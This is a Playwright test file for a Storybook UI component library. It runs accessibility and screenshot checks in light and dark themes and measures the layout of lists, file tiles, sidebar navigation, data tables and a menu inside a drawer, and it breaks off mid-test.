import { readFileSync } from 'node:fs';
import AxeBuilder from '@axe-core/playwright';
import { expect, test, type Locator, type Page } from '@playwright/test';

interface IndexEntry {
  id: string;
  type: 'story' | 'docs';
  tags?: string[];
}

// Built by `storybook build` (stories:test runs it first). Every story is checked in both themes.
const index = JSON.parse(readFileSync(new URL('../storybook-static/index.json', import.meta.url), 'utf8')) as {
  entries: Record<string, IndexEntry>;
};
const stories = Object.values(index.entries).filter((e) => e.type === 'story');
const themes = ['light', 'dark'] as const;
// A story tagged `phone` renders at phone width: that is what compact means (below md).
const DESKTOP = { width: 800, height: 600 };
const PHONE = { width: 390, height: 600 };

test('the index has stories', () => {
  expect(stories.length).toBeGreaterThan(0);
});

for (const { id, tags } of stories) {
  for (const theme of themes) {
    test(`${id} (${theme})`, async ({ page }) => {
      await page.setViewportSize(tags?.includes('phone') ? PHONE : DESKTOP);
      await page.goto(`/iframe.html?id=${id}&globals=theme:${theme}&viewMode=story`);
      await page.locator('#storybook-root > *').first().waitFor();
      // A story tagged `opens` opens its popover in its play function: check and shoot it open.
      if (tags?.includes('opens')) await page.getByRole('dialog').waitFor();
      // A story tagged `expands` opens its disclosure in its play function: shoot it open.
      if (tags?.includes('expands')) await page.locator('#storybook-root [aria-expanded="true"]').first().waitFor();
      await expect(page.locator('html')).toHaveAttribute('data-theme', theme);
      await page.evaluate(() => document.fonts.ready);

      const { violations } = await new AxeBuilder({ page }).analyze();
      const blocking = violations.filter((v) => v.impact === 'serious' || v.impact === 'critical');
      expect(
        blocking.map((v) => v.id),
        `serious/critical axe violations:\n${blocking.map((v) => `${v.id}: ${v.help} (${v.nodes.length} nodes)`).join('\n')}`,
      ).toEqual([]);

      await expect(page).toHaveScreenshot(`${id}-${theme}.png`, { fullPage: true });
    });
  }
}

// Real layout: a badge in a 390px box must end inside it (jsdom can't measure). Padding counts, so it needs border-box.
test('components-statusbadge--long-text stays inside its 390px box', async ({ page }) => {
  await page.setViewportSize({ width: 800, height: 600 });
  await page.goto('/iframe.html?id=components-statusbadge--long-text&viewMode=story');
  const badge = page.locator('#storybook-root span[title]').first().locator('xpath=..');
  await badge.waitFor();
  const box = await badge.boundingBox();
  const container = await page.locator('#storybook-root > div').first().boundingBox();
  expect(box && container).toBeTruthy();
  expect(container!.width).toBe(390);
  expect(box!.x + box!.width).toBeLessThanOrEqual(container!.x + container!.width + 0.5);
});

// ListRow at 390px: rows, the title control and the trailing button all end inside the box, and nothing scrolls sideways.
test('components-list--long-title stays inside its 390px box', async ({ page }) => {
  await page.setViewportSize({ width: 800, height: 600 });
  await page.goto('/iframe.html?id=components-list--long-title&viewMode=story');
  const container = page.locator('#storybook-root > div').first();
  await page.getByRole('list', { name: 'Long names' }).waitFor();
  const box = (await container.boundingBox())!;
  expect(box.width).toBe(390);
  const right = box.x + box.width + 0.5;
  for (const el of await page.locator('#storybook-root li, #storybook-root li button, #storybook-root li [title]').all()) {
    const b = (await el.boundingBox())!;
    expect(b.x + b.width, await el.evaluate((n) => n.outerHTML.slice(0, 80))).toBeLessThanOrEqual(right);
  }
  expect(await container.evaluate((n) => n.scrollWidth <= n.clientWidth)).toBe(true);
  // The long title really is truncated (and the trailing control kept its size).
  const title = page.getByRole('button', { name: /^Quarterly finance export/ });
  expect(await title.evaluate((n) => n.scrollWidth > n.clientWidth)).toBe(true);
  const remove = (await page.getByRole('button', { name: /^Remove Quarterly/ }).boundingBox())!;
  expect(remove.width).toBeGreaterThanOrEqual(30);
});

// The switch follows the row's own width: the window stays at 1200px and only the box around the list changes.
test('components-list: controls that leave the name no room go under it, small ones stay beside it', async ({ page }) => {
  await page.setViewportSize({ width: 1200, height: 900 });
  const look = async (story: string, list: string, width: number) => {
    await page.goto(`/iframe.html?id=components-list--${story}&viewMode=story`);
    await page.getByRole('list', { name: list }).waitFor();
    return page.locator('#storybook-root > div').first().evaluate((box, w) => {
      box.style.width = `${w}px`;
      return {
        sideways: box.scrollWidth - box.clientWidth,
        rows: [...box.querySelectorAll('li')].map((li) => {
          const trailing = li.querySelector('[data-part="trailing"]')!;
          const t = trailing.getBoundingClientRect();
          const column = li.querySelector('[title], span.ax-block')!.parentElement!;
          const words = column.getBoundingClientRect();
          // The avatar's own tile, wherever the row puts it.
          const leading = li.querySelector('span[aria-hidden="true"]')?.getBoundingClientRect();
          const button = [...trailing.children].at(-1)!.getBoundingClientRect();
          const chevron = li.querySelector('[data-part="indicator"]')?.parentElement;
          return {
            place: t.top >= words.bottom ? 'below' : t.left >= words.right ? 'beside' : 'overlapping',
            // How far the last control ends from the row's own end padding (or its chevron), and how much width the words have.
            fromEnd: Math.round((chevron ? chevron.getBoundingClientRect().left - 12 : li.getBoundingClientRect().right - 12) - button.right),
            words: Math.round(words.width),
            // The leading part is level with the words, not with the words and the controls under them.
            drift: leading ? Math.abs(Math.round(leading.top + leading.height / 2 - (words.top + words.height / 2))) : null,
          };
        }),
      };
    }, width);
  };
  // At 400px the name would get about 128px: not enough for a long one.
  for (const width of [280, 320, 390, 400]) {
    const { sideways, rows } = await look('long-title-wide-trailing', 'Wide controls', width);
    expect.soft(sideways, `wide controls at ${width}`).toBeLessThanOrEqual(0);
    expect.soft(rows.map((r) => r.place), `wide controls at ${width}`).toEqual(['below', 'below', 'below', 'below']);
    expect.soft(rows.map((r) => r.fromEnd), `wide controls at ${width}`).toEqual([0, 0, 0, 0]);
    expect.soft(rows.map((r) => r.drift), `wide controls at ${width}`).toEqual([null, 0, null, null]);
  }
  for (const width of [560, 640, 800, 1100]) {
    const { sideways, rows } = await look('long-title-wide-trailing', 'Wide controls', width);
    expect.soft(sideways, `wide controls at ${width}`).toBeLessThanOrEqual(0);
    expect.soft(rows.map((r) => r.place), `wide controls at ${width}`).toEqual(['beside', 'beside', 'beside', 'beside']);
  }
  for (const width of [375, 390, 640, 1100]) {
    const { sideways, rows } = await look('long-title-small-trailing', 'Small controls', width);
    expect.soft(sideways, `small controls at ${width}`).toBeLessThanOrEqual(0);
    expect.soft(rows.map((r) => r.place), `small controls at ${width}`).toEqual(['beside', 'beside', 'beside']);
    for (const r of rows) expect.soft(r.words, `small controls at ${width}`).toBeGreaterThanOrEqual(173);
  }
  // In a narrower place, an avatar and a badge together no longer leave the name its room.
  const narrow = await look('long-title-small-trailing', 'Small controls', 326);
  expect.soft(narrow.sideways).toBeLessThanOrEqual(0);
  expect.soft(narrow.rows.map((r) => r.place)).toEqual(['beside', 'below', 'beside']);
});

// A box sized by its content ignores a flex-basis, so it could give a short name no room and send its controls below.
test('components-list--content-sized keeps controls beside short names', async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 600 });
  await page.goto('/iframe.html?id=components-list--content-sized&viewMode=story');
  await page.getByRole('list', { name: 'Content-sized, compact' }).waitFor();
  const beside = await page.locator('#storybook-root [data-part="trailing"]').evaluateAll((all) =>
    all.map((t) => t.getBoundingClientRect().left >= t.previousElementSibling!.getBoundingClientRect().right),
  );
  expect(beside).toEqual([true, true, true]);
});

// What a row holds under its words starts where the words do.
test('components-list--with-below-notice lines `below` up with the title', async ({ page }) => {
  await page.goto('/iframe.html?id=components-list--with-below-notice&viewMode=story');
  const title = page.getByText('Rook Bot for Rook', { exact: true });
  await title.waitFor();
  const x = async (l: Locator) => (await l.boundingBox())!.x;
  expect(await x(page.getByText('Bob is away until Monday.'))).toBe(await x(title));
  // With something to see it keeps clear of the row's edge; with only a live region it takes no room.
  const [filled, empty] = await page
    .getByText('Bob is away until Monday.')
    .locator('xpath=..')
    .evaluate((el) => {
      const before = getComputedStyle(el).paddingBottom;
      el.innerHTML = '<span class="ax-sr-only">Saved</span><div></div>';
      return [before, el.getBoundingClientRect().height];
    });
  expect(filled).not.toBe('0px');
  expect(empty).toBe(0);
});

// Rows are told apart by space, not lines.
test('components-list--basic draws no line on any row', async ({ page }) => {
  await page.goto('/iframe.html?id=components-list--basic&viewMode=story');
  await page.getByRole('list', { name: 'Connectors' }).waitFor();
  const widths = await page.locator('#storybook-root li').evaluateAll((lis) =>
    lis.map((li) => {
      const s = getComputedStyle(li);
      return [s.borderTopWidth, s.borderBottomWidth, s.borderLeftWidth, s.borderRightWidth].join(' ');
    }),
  );
  expect(widths).toEqual(['0px 0px 0px 0px', '0px 0px 0px 0px', '0px 0px 0px 0px']);
});

// In the dark theme a browser draws a disabled box or radio almost like one that can be picked, so ours is dimmed. One that
// is picked isn't: dimmed as well, it looked like the ones that aren't.
test('a disabled checkbox or radio is dimmed, but not a picked one', async ({ page }) => {
  const opacity = async (story: string, role: 'checkbox' | 'radio', names: string[]) => {
    await page.goto(`/iframe.html?id=components-${story}&globals=theme:dark&viewMode=story`);
    return Promise.all(names.map((name) => page.getByRole(role, { name }).evaluate((el) => getComputedStyle(el).opacity)));
  };
  expect.soft(await opacity('checkbox--disabled', 'checkbox', ['Disabled, off', 'Disabled, on'])).toEqual(['0.5', '1']);
  // Juniper is picked, and only Scout is disabled.
  expect.soft(await opacity('radiogroup--list', 'radio', ['Juniper', 'Fern', 'Scout'])).toEqual(['1', '1', '0.5']);
  expect.soft(await opacity('radiogroup--disabled', 'radio', ['Juniper', 'Fern', 'Scout'])).toEqual(['1', '0.5', '0.5']);
});

// The thumb is a pseudo-element, so jsdom can't place it. Its offset counts from inside the track's border.
for (const [story, side] of [['default', 'start'], ['checked', 'end']] as const) {
  test(`components-switch--${story}: the thumb is inside the track, 4px from its ${side}`, async ({ page }) => {
    await page.goto(`/iframe.html?id=components-switch--${story}&viewMode=story`);
    const sw = page.getByRole('switch');
    await sw.waitFor();
    const at = await sw.evaluate((el) => {
      const thumb = getComputedStyle(el, '::before');
      const px = (v: string) => Number.parseFloat(v);
      const border = px(getComputedStyle(el).borderLeftWidth);
      const start = border + px(thumb.left) + px(thumb.borderLeftWidth);
      return { start, end: el.getBoundingClientRect().width - start - px(thumb.width) };
    });
    // The fill is 16px between two transparent borders, and what shows is 4px in from the track's edge.
    expect(at[side]).toBe(4);
    expect(at.start).toBeGreaterThanOrEqual(4);
    expect(at.end).toBeGreaterThanOrEqual(4);
  });
}

// Review Focus 3: the row opens from anywhere on it, but never from its own trailing controls.
test('components-list--openable-with-trailing-switch: row body opens, trailing controls do not', async ({ page }) => {
  await page.goto('/iframe.html?id=components-list--openable-with-trailing-switch&viewMode=story');
  const status = page.getByText(/^Opened: /);
  await expect(status).toHaveText('Opened: nothing yet');
  const row = page.getByRole('listitem').filter({ hasText: 'GitHub' });
  const rb = (await row.boundingBox())!;
  const tb = (await page.getByRole('button', { name: 'GitHub', exact: true }).boundingBox())!;
  // Off the title text: on the description line, near the row's left edge, and in the gap before the trailing controls.
  await page.mouse.click(rb.x + 4, rb.y + rb.height - 6);
  await expect(status).toHaveText('Opened: GitHub');
  const sw = page.getByRole('switch', { name: 'Use GitHub' });
  const sb = (await sw.boundingBox())!;
  const p = { x: sb.x - 24, y: sb.y + sb.height / 2 };
  const onTitle = p.x >= tb.x && p.x <= tb.x + tb.width && p.y >= tb.y && p.y <= tb.y + tb.height;
  expect(onTitle).toBe(false);
  await page.mouse.click(p.x, p.y);
  await expect(status).toHaveText('Opened: GitHub, GitHub');
  // Trailing: the switch toggles and the row stays shut; same for keyboard.
  await expect(sw).toBeChecked();
  await sw.click();
  await expect(sw).not.toBeChecked();
  await sw.focus();
  await page.keyboard.press('Space');
  await expect(sw).toBeChecked();
  await expect(status).toHaveText('Opened: GitHub, GitHub');
  // Tab order: title, then the trailing controls, then the next row's title. Enter on the title opens.
  await page.getByRole('button', { name: 'GitHub', exact: true }).focus();
  await page.keyboard.press('Enter');
  await expect(status).toHaveText('Opened: GitHub, GitHub, GitHub');
  const focused = async () => page.evaluate(() => document.activeElement?.getAttribute('aria-label') ?? document.activeElement?.textContent);
  await page.keyboard.press('Tab');
  expect(await focused()).toBe('Use GitHub');
  await page.keyboard.press('Tab');
  expect(await focused()).toBe('Remove GitHub');
  await page.keyboard.press('Tab');
  expect(await focused()).toBe('Linear');
  // Keyboard-activating a trailing button doesn't open its row either.
  await page.getByRole('button', { name: 'Remove GitHub' }).focus();
  await page.keyboard.press('Enter');
  await expect(page.getByRole('switch', { name: 'Use GitHub' })).toHaveCount(0);
  await expect(status).toHaveText('Opened: GitHub, GitHub, GitHub');
});

// Expand-only rows toggle from anywhere on the row, with one Tab stop; the chevron is decorative.
test('components-list--expandable: an expand-only row toggles from the row body', async ({ page }) => {
  await page.goto('/iframe.html?id=components-list--expandable&viewMode=story');
  const toggle = page.getByRole('button', { name: 'Schedule', exact: true });
  await expect(toggle).toHaveAttribute('aria-expanded', 'false');
  await expect(page.getByText('Runs weekly.')).toHaveCount(0);
  const row = page.getByRole('listitem').filter({ hasText: 'Schedule' });
  const rb = (await row.boundingBox())!;
  // Far right, on the decorative chevron: not the title text.
  await page.mouse.click(rb.x + rb.width - 12, rb.y + rb.height / 2);
  await expect(toggle).toHaveAttribute('aria-expanded', 'true');
  await expect(page.getByText('Runs weekly.')).toBeVisible();
  await page.keyboard.press('Tab');
  expect(await page.evaluate(() => document.activeElement?.textContent)).toBe('Last run');
});

// The trailing controls' z-index stays inside the row (the row box is isolated): a fixed header earlier in the page at
// the same z-index still paints over a switch scrolled under it.
test('components-list--openable-with-trailing-switch: an overlay above the row wins over trailing controls', async ({ page }) => {
  await page.goto('/iframe.html?id=components-list--openable-with-trailing-switch&viewMode=story');
  const sw = page.getByRole('switch', { name: 'Use GitHub' });
  const sb = (await sw.boundingBox())!;
  await page.evaluate(() => {
    const header = document.createElement('div');
    header.id = 'sticky-fixture';
    Object.assign(header.style, { position: 'fixed', top: '0', left: '0', width: '100%', height: '200px', zIndex: '10', background: 'gray' });
    document.body.prepend(header);
  });
  const hit = await page.evaluate(
    ([x, y]) => {
      const el = document.elementFromPoint(x!, y!);
      return el?.id || `${el?.tagName} ${el?.getAttribute('aria-label') ?? ''}`;
    },
    [sb.x + sb.width / 2, sb.y + sb.height / 2],
  );
  expect(hit).toBe('sticky-fixture');
});

// TimelineEntry at 390px: every entry, its time and its link end inside the box, and the long text is clamped (not wrapped
// to full height) so a row stays a few lines tall.
test('components-timeline--long-text stays inside its 390px box', async ({ page }) => {
  await page.setViewportSize({ width: 800, height: 600 });
  await page.goto('/iframe.html?id=components-timeline--long-text&viewMode=story');
  const container = page.locator('#storybook-root > div').first();
  await page.getByRole('list', { name: 'Long entries' }).waitFor();
  const box = (await container.boundingBox())!;
  expect(box.width).toBe(390);
  const right = box.x + box.width + 0.5;
  for (const el of await page.locator('#storybook-root li, #storybook-root li time, #storybook-root li a, #storybook-root li p').all()) {
    const b = (await el.boundingBox())!;
    expect(b.x + b.width, await el.evaluate((n) => n.outerHTML.slice(0, 80))).toBeLessThanOrEqual(right);
  }
  expect(await container.evaluate((n) => n.scrollWidth <= n.clientWidth)).toBe(true);
  const link = (await page.getByRole('link', { name: 'See what it did, 5 min ago' }).boundingBox())!;
  expect(link.width).toBeGreaterThanOrEqual(24);
  // Clamped to two lines: the first entry's text box is no taller than two computed lines.
  const textEl = page.locator('#storybook-root li').first().locator('[data-part="text"]');
  const text = (await textEl.boundingBox())!;
  const lineHeight = await textEl.evaluate((n) => parseFloat(getComputedStyle(n).lineHeight));
  expect(lineHeight).toBeGreaterThan(0);
  expect(text.height).toBeLessThanOrEqual(2 * lineHeight + 2);
});

// FileTile at 390px (Review Focus 2): every tile ends inside the box, nothing scrolls sideways, and each 80-character
// filename keeps its extension: the stem is the part that truncates, the ".csv" node is whole and inside its tile.
const LONG_FILE = 'quarterly-report-final-really-final-for-the-leadership-offsite-all-appendix1.csv';
for (const story of ['card-long-name', 'row-long-name', 'chip-long-name']) {
  test(`components-filetile--${story} stays inside its 390px box and keeps the extension`, async ({ page }) => {
    await page.setViewportSize({ width: 800, height: 600 });
    await page.goto(`/iframe.html?id=components-filetile--${story}&viewMode=story`);
    const container = page.locator('#storybook-root > div').first();
    await page.locator('#storybook-root [title]').first().waitFor();
    const box = (await container.boundingBox())!;
    expect(box.width).toBe(390);
    const right = box.x + box.width + 0.5;
    const tiles = page.locator('#storybook-root .ax-isolate');
    expect(await tiles.count()).toBeGreaterThanOrEqual(2);
    for (const el of [...(await tiles.all()), ...(await page.locator('#storybook-root [title], #storybook-root button').all())]) {
      const b = (await el.boundingBox())!;
      expect(b.x + b.width, await el.evaluate((n) => n.outerHTML.slice(0, 80))).toBeLessThanOrEqual(right);
    }
    expect(await container.evaluate((n) => n.scrollWidth <= n.clientWidth)).toBe(true);
    if (story === 'chip-long-name') {
      for (const tile of await tiles.all()) expect((await tile.boundingBox())!.width).toBeLessThanOrEqual(280.5);
    }
    const names = await page.locator(`#storybook-root [title="${LONG_FILE}"]`).all();
    expect(names.length).toBeGreaterThanOrEqual(1);
    for (const name of names) {
      const stem = name.locator(':scope > span').nth(0);
      const ext = name.locator(':scope > span').nth(1);
      expect(await ext.textContent()).toBe('.csv');
      expect(await stem.evaluate((n) => n.scrollWidth > n.clientWidth)).toBe(true);
      expect(await ext.evaluate((n) => n.scrollWidth <= n.clientWidth)).toBe(true);
      const eb = (await ext.boundingBox())!;
      const tb = (await name.locator('xpath=ancestor::*[contains(concat(" ", @class, " "), " ax-isolate ")][1]').boundingBox())!;
      expect(eb.width).toBeGreaterThan(10);
      expect(eb.x).toBeGreaterThanOrEqual(tb.x);
      expect(eb.x + eb.width).toBeLessThanOrEqual(tb.x + tb.width + 0.5);
    }
  });
}

// The chip hugs a short name, and the whole chip (not only its text) opens it.
test('components-filetile--chip: a short chip hugs its name and opens from anywhere on it', async ({ page }) => {
  await page.goto('/iframe.html?id=components-filetile--chip&viewMode=story');
  const button = page.getByRole('button', { name: 'Download budget.csv' });
  await button.waitFor();
  const tile = button.locator('xpath=ancestor::*[contains(concat(" ", @class, " "), " ax-isolate ")][1]');
  const tb = (await tile.boundingBox())!;
  expect(tb.width).toBeLessThan(280);
  expect(tb.height).toBeGreaterThanOrEqual(44);
  // The icon square is under the click layer: hitting it hits the button.
  const hit = await page.evaluate(([x, y]) => document.elementFromPoint(x!, y!)?.getAttribute('aria-label'), [tb.x + 12, tb.y + tb.height / 2]);
  expect(hit).toBe('Download budget.csv');
  // The name sits above the layer, so a hover there reaches its title (the full name), and it is still inside the button.
  const nb = (await page.getByTitle('budget.csv').boundingBox())!;
  const onName = await page.evaluate(([x, y]) => {
    const el = document.elementFromPoint(x!, y!);
    return [el?.closest('[title]')?.getAttribute('title'), el?.closest('button')?.getAttribute('aria-label')];
  }, [nb.x + 4, nb.y + nb.height / 2]);
  expect(onName).toEqual(['budget.csv', 'Download budget.csv']);
});

// An image attachment stays viewable inline: at 390px each preview card ends inside the box and its 320px cap, the
// picture sits whole inside its 200px preview box, and nothing scrolls sideways.
test('components-filetile--image-preview-phone keeps each preview inside its card', async ({ page }) => {
  await page.setViewportSize({ width: 800, height: 600 });
  await page.goto('/iframe.html?id=components-filetile--image-preview-phone&viewMode=story');
  const container = page.locator('#storybook-root > div').first();
  await page.getByRole('button', { name: 'Download panorama.png' }).waitFor();
  await page.waitForFunction(() => Array.from(document.querySelectorAll('#storybook-root img')).every((i) => (i as HTMLImageElement).complete));
  const box = (await container.boundingBox())!;
  expect(box.width).toBe(390);
  const tiles = await page.locator('#storybook-root .ax-isolate').all();
  expect(tiles).toHaveLength(2);
  for (const tile of tiles) {
    const tb = (await tile.boundingBox())!;
    expect(tb.x + tb.width).toBeLessThanOrEqual(box.x + box.width + 0.5);
    expect(tb.width).toBeLessThanOrEqual(320.5);
    const pb = (await tile.locator('[data-part="preview"]').boundingBox())!;
    expect(pb.height).toBeGreaterThan(199.5);
    expect(pb.height).toBeLessThanOrEqual(200.5);
    const ib = (await tile.locator('[data-part="preview"] img').boundingBox())!;
    expect(ib.width).toBeGreaterThan(20);
    expect(ib.height).toBeGreaterThan(20);
    expect(ib.x).toBeGreaterThanOrEqual(pb.x - 0.5);
    expect(ib.y).toBeGreaterThanOrEqual(pb.y - 0.5);
    expect(ib.x + ib.width).toBeLessThanOrEqual(pb.x + pb.width + 0.5);
    expect(ib.y + ib.height).toBeLessThanOrEqual(pb.y + pb.height + 0.5);
  }
  expect(await container.evaluate((n) => n.scrollWidth <= n.clientWidth)).toBe(true);
});

// NavItem in the 258px Sidebar: an 80-character current label truncates (its full text in title), every row part ends
// inside the column, the row's menu keeps its size, and nothing scrolls sideways.
const LONG_NAV = 'Quarterly finance export for the leadership offsite, final version three, signed';
test('components-nav--long-label stays inside the sidebar', async ({ page }) => {
  await page.setViewportSize({ width: 800, height: 600 });
  await page.goto('/iframe.html?id=components-nav--long-label&viewMode=story');
  const aside = page.getByRole('complementary', { name: 'Sidebar' });
  const list = aside.getByRole('list', { name: 'Chats' });
  await list.waitFor();
  const box = (await aside.boundingBox())!;
  expect(box.width).toBe(258);
  const right = box.x + box.width + 0.5;
  const parts = await aside.locator('li, li button, [title]').all();
  expect(parts.length).toBeGreaterThanOrEqual(6);
  for (const el of parts) {
    const b = (await el.boundingBox())!;
    expect(b.x + b.width, await el.evaluate((n) => n.outerHTML.slice(0, 80))).toBeLessThanOrEqual(right);
  }
  for (const el of [aside, aside.getByRole('navigation', { name: 'Workspace' }), list]) {
    expect(await el.evaluate((n) => n.scrollWidth <= n.clientWidth)).toBe(true);
  }
  expect(await aside.getByTitle(LONG_NAV).evaluate((n) => n.scrollWidth > n.clientWidth)).toBe(true);
  // The browser shows a title for what is under the pointer, so nothing may lie over the words that carry it.
  const words = (await aside.getByTitle(LONG_NAV).boundingBox())!;
  const pointed = await page.evaluate(
    ([x, y]) => document.elementFromPoint(x!, y!)?.closest('[title]')?.getAttribute('title'),
    [words.x + words.width / 2, words.y + words.height / 2],
  );
  expect(pointed, 'the full name, on pointing at the cut one').toBe(LONG_NAV);
  const menu = (await aside.getByRole('button', { name: `Options for ${LONG_NAV}` }).boundingBox())!;
  expect(menu.width).toBeGreaterThanOrEqual(28);
});

// A click on a row's trailing menu never selects the row; a click on the row itself does.
test('components-nav--in-sidebar: a trailing click never selects', async ({ page }) => {
  await page.setViewportSize({ width: 800, height: 600 });
  await page.goto('/iframe.html?id=components-nav--in-sidebar&viewMode=story');
  const status = page.getByText(/^Showing: /);
  await expect(status).toHaveText('Showing: Today');
  await page.getByRole('button', { name: 'Options for Invoice follow-ups' }).click();
  await expect(status).toHaveText('Showing: Today');
  await page.getByRole('button', { name: 'Invoice follow-ups', exact: true }).click();
  await expect(status).toHaveText('Showing: Invoice follow-ups');
});

// At md+ a row's menu is transparent until its row is hovered, focus is inside the row, or the menu is open (Radix
// marks an open trigger data-state="open"). Rows are 34px, compact rows 28px.
test('components-nav--in-sidebar: the row menu shows on hover, focus within or an open menu', async ({ page }) => {
  await page.setViewportSize({ width: 800, height: 600 });
  await page.goto('/iframe.html?id=components-nav--in-sidebar&viewMode=story');
  // The trailing slot is the menu button's parent: its opacity is what shows or hides the control.
  const opacity = (menu: Locator) => menu.evaluate((n) => getComputedStyle(n.parentElement!).opacity);
  const invoice = page.getByRole('button', { name: 'Options for Invoice follow-ups' });
  const release = page.getByRole('button', { name: 'Options for Release notes draft' });
  await invoice.waitFor();
  expect(await opacity(invoice)).toBe('0');
  await page.getByRole('button', { name: 'Invoice follow-ups', exact: true }).hover();
  expect(await opacity(invoice)).toBe('1');
  expect(await opacity(release)).toBe('0');

  // Off the sidebar, with focus inside another row: that row's menu shows, the hovered one's no longer does.
  await page.mouse.move(790, 590);
  await page.getByRole('button', { name: 'Release notes draft', exact: true }).focus();
  expect(await opacity(release)).toBe('1');
  expect(await opacity(invoice)).toBe('0');
  // An open menu keeps it shown after hover and focus have left (the menu itself is portaled out of the row).
  await page.evaluate(() => (document.activeElement as HTMLElement | null)?.blur());
  expect(await opacity(release)).toBe('0');
  await release.evaluate((n) => n.setAttribute('data-state', 'open'));
  expect(await opacity(release)).toBe('1');

  expect((await page.getByRole('button', { name: 'Tasks', exact: true }).boundingBox())!.height).toBe(34);
  expect((await page.getByRole('button', { name: 'Quarterly planning', exact: true }).boundingBox())!.height).toBe(28);
});

// Below md the rows are 44px touch targets (here in AppShell's drawer at phone width).
test('components-appshell--compact-open: drawer rows are 44px', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 600 });
  await page.goto('/iframe.html?id=components-appshell--compact-open&viewMode=story');
  const today = page.getByRole('dialog', { name: 'Navigation' }).getByRole('button', { name: 'Today', exact: true });
  await today.waitFor();
  expect((await today.boundingBox())!.height).toBe(44);
});

// DataTable short of room: each row is a block of labelled lines, so nothing scrolls sideways, and it still reads as a table
// (a display other than table's own drops the semantics unless the roles are written out).
test('components-datatable--wide-hidden-caption stacks its rows on a phone and stays a table', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 600 });
  await page.goto('/iframe.html?id=components-datatable--wide-hidden-caption&viewMode=story');
  const table = page.getByRole('table', { name: "Team agents' own bots" });
  await table.waitFor();
  expect(await table.locator('xpath=..').evaluate((n) => n.scrollWidth <= n.clientWidth)).toBe(true);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth)).toBe(true);
  await expect(table.getByRole('columnheader')).toHaveText(['Bot', 'Set up by', 'Added', 'Status', 'Actions']);
  const cells = table.getByRole('row').nth(1).getByRole('cell');
  await expect(cells).toHaveCount(5);
  const label = (n: number) => cells.nth(n).evaluate((el) => getComputedStyle(el, '::before').content);
  expect(await label(0)).toBe('none');
  // The empty text after the slash keeps a screen reader from hearing the header twice.
  expect(await label(1)).toBe('"Set up by" / ""');
  expect(await label(4)).toBe('none');
  // Each cell is its own line, in column order.
  const tops = await cells.evaluateAll((els) => els.map((el) => el.getBoundingClientRect().top));
  expect(tops).toEqual([...tops].sort((x, y) => x - y));
  expect(new Set(tops).size).toBe(5);
});

test('components-datatable--short-cells-beside-grow: a cell stays on one line beside a column that grows', async ({ page }) => {
  await page.setViewportSize({ width: 800, height: 600 });
  await page.goto('/iframe.html?id=components-datatable--short-cells-beside-grow&viewMode=story');
  const table = page.getByRole('table', { name: 'Files' });
  await table.waitFor();
  const lines = await table.getByRole('cell').evaluateAll((els) =>
    els.map((el) => {
      const text = document.createRange();
      text.selectNodeContents(el.firstElementChild!.firstChild!);
      return text.getClientRects().length;
    }),
  );
  // The dates, the headers, and a short name in a column that may wrap; a long name stops at 240px.
  expect([lines[1], lines[2], lines[4]]).toEqual([1, 1, 1]);
  const heads = await table.getByRole('columnheader').evaluateAll((els) => els.map((el) => el.getBoundingClientRect().height));
  expect(new Set(heads).size).toBe(1);
  const long = await table.getByRole('cell').nth(5).evaluate((el) => el.firstElementChild!.getBoundingClientRect().width);
  expect(long).toBeLessThanOrEqual(240);
  expect(long).toBeGreaterThan(200);
  // An aligned Stack around it must not shrink it to nothing.
  await table.evaluate((t) => {
    const room = t.parentElement!.parentElement!;
    Object.assign(room.style, { display: 'flex', flexDirection: 'column', alignItems: 'flex-start' });
  });
  expect((await table.boundingBox())!.width).toBeGreaterThan(500);
});

// DataTable: inline code in a column sized to content, beside a long grow column. Inline code must keep its words whole
// (break-words, not break-anywhere): anywhere drops its min-content width to one character, the grow column then takes
// all the width, and the name splits mid-word (Admin › Default routines). Each name is at least as wide as its longest
// word, measured in its own font.
test('components-datatable--code-name-beside-long-text keeps each code name\'s longest word whole', async ({ page }) => {
  await page.goto('/iframe.html?id=components-datatable--code-name-beside-long-text&viewMode=story');
  const names = page.locator('#storybook-root td code');
  await names.first().waitFor();
  await page.evaluate(() => document.fonts.ready);
  expect(await names.count()).toBe(2);
  for (const name of await names.all()) {
    const { width, longest, word } = await name.evaluate((n) => {
      const ctx = document.createElement('canvas').getContext('2d')!;
      ctx.font = getComputedStyle(n).font;
      // A word ends at a space or just after a hyphen: the places a line may break without break-anywhere.
      const words = (n.textContent ?? '').split(/\s+|(?<=-)/).filter(Boolean);
      const widths = words.map((w) => ctx.measureText(w).width);
      const i = widths.indexOf(Math.max(...widths));
      return { width: n.getBoundingClientRect().width, longest: widths[i]!, word: words[i]! };
    });
    expect(width, `"${word}"`).toBeGreaterThanOrEqual(longest - 0.5);
  }
});

// Menu is never modal (AXWM-3), so inside a modal Dialog (the phone drawer) its content needs its own scroll lock, or the
// drawer's lock swallows the wheel and touch over it. jsdom can't see either lock, so this is a real-browser check.
test('components-menu--inside-drawer: a long menu and its submenu scroll by wheel in the drawer, and the page is clickable after', async ({ page }) => {
  await page.setViewportSize(PHONE);
  await page.goto('/iframe.html?id=components-menu--inside-drawer&viewMode=story');
  await page.getByRole('button', { name: 'Open navigation' }).click();
  const trigger = page.getByRole('button', { name: /Switch agent$/ });
  await trigger.click();
  const menu = page.getByRole('menu').first();
  await menu.waitFor();
  const wheelOver = async (target: typeof menu) => {
    const box = await target.boundingBox();
    expect(box).toBeTruthy();
    await page.mouse.move(box!.x + box!.width / 2, box!.y + box!.height / 2);
    await page.mouse.wheel(0, 400);
  };

  expect(await menu.evaluate((el) => el.scrollTop)).toBe(0);
  await wheelOver(menu);
  await expect.poll(() => menu.evaluate((el) => el.scrollTop)).toBeGreaterThan(0);

  // The submenu is its own portalled layer; it scrolls too.
  await menu.evaluate((el) => (el.scrollTop = 0));
  await page.getByRole('menuitem', { name: 'Archived agents' }).hover();
  const sub = page.getByRole('menu', { name: 'Archived agents' });
  await sub.waitFor();
  expect(await sub.evaluate((el) => el.scrollTop)).toBe(0);
  await wheelOver(sub);
  await expect.poll(() => sub.evaluate((el) => el.scrollTop)).toBeGreaterThan(0);

  // Escape closes the whole menu (the drawer stays). Then picking closes the menu and the drawer, so the trigger
  // unmounts: the page must not be left frozen.
  await page.keyboard.press('Escape');
  await expect(page.getByRole('menu')).toHaveCount(0);
  await trigger.click();
  await page.getByRole('menuitem', { name: 'Agent 40' }).click();
  await expect(page.getByRole('menu')).toHaveCount(0);
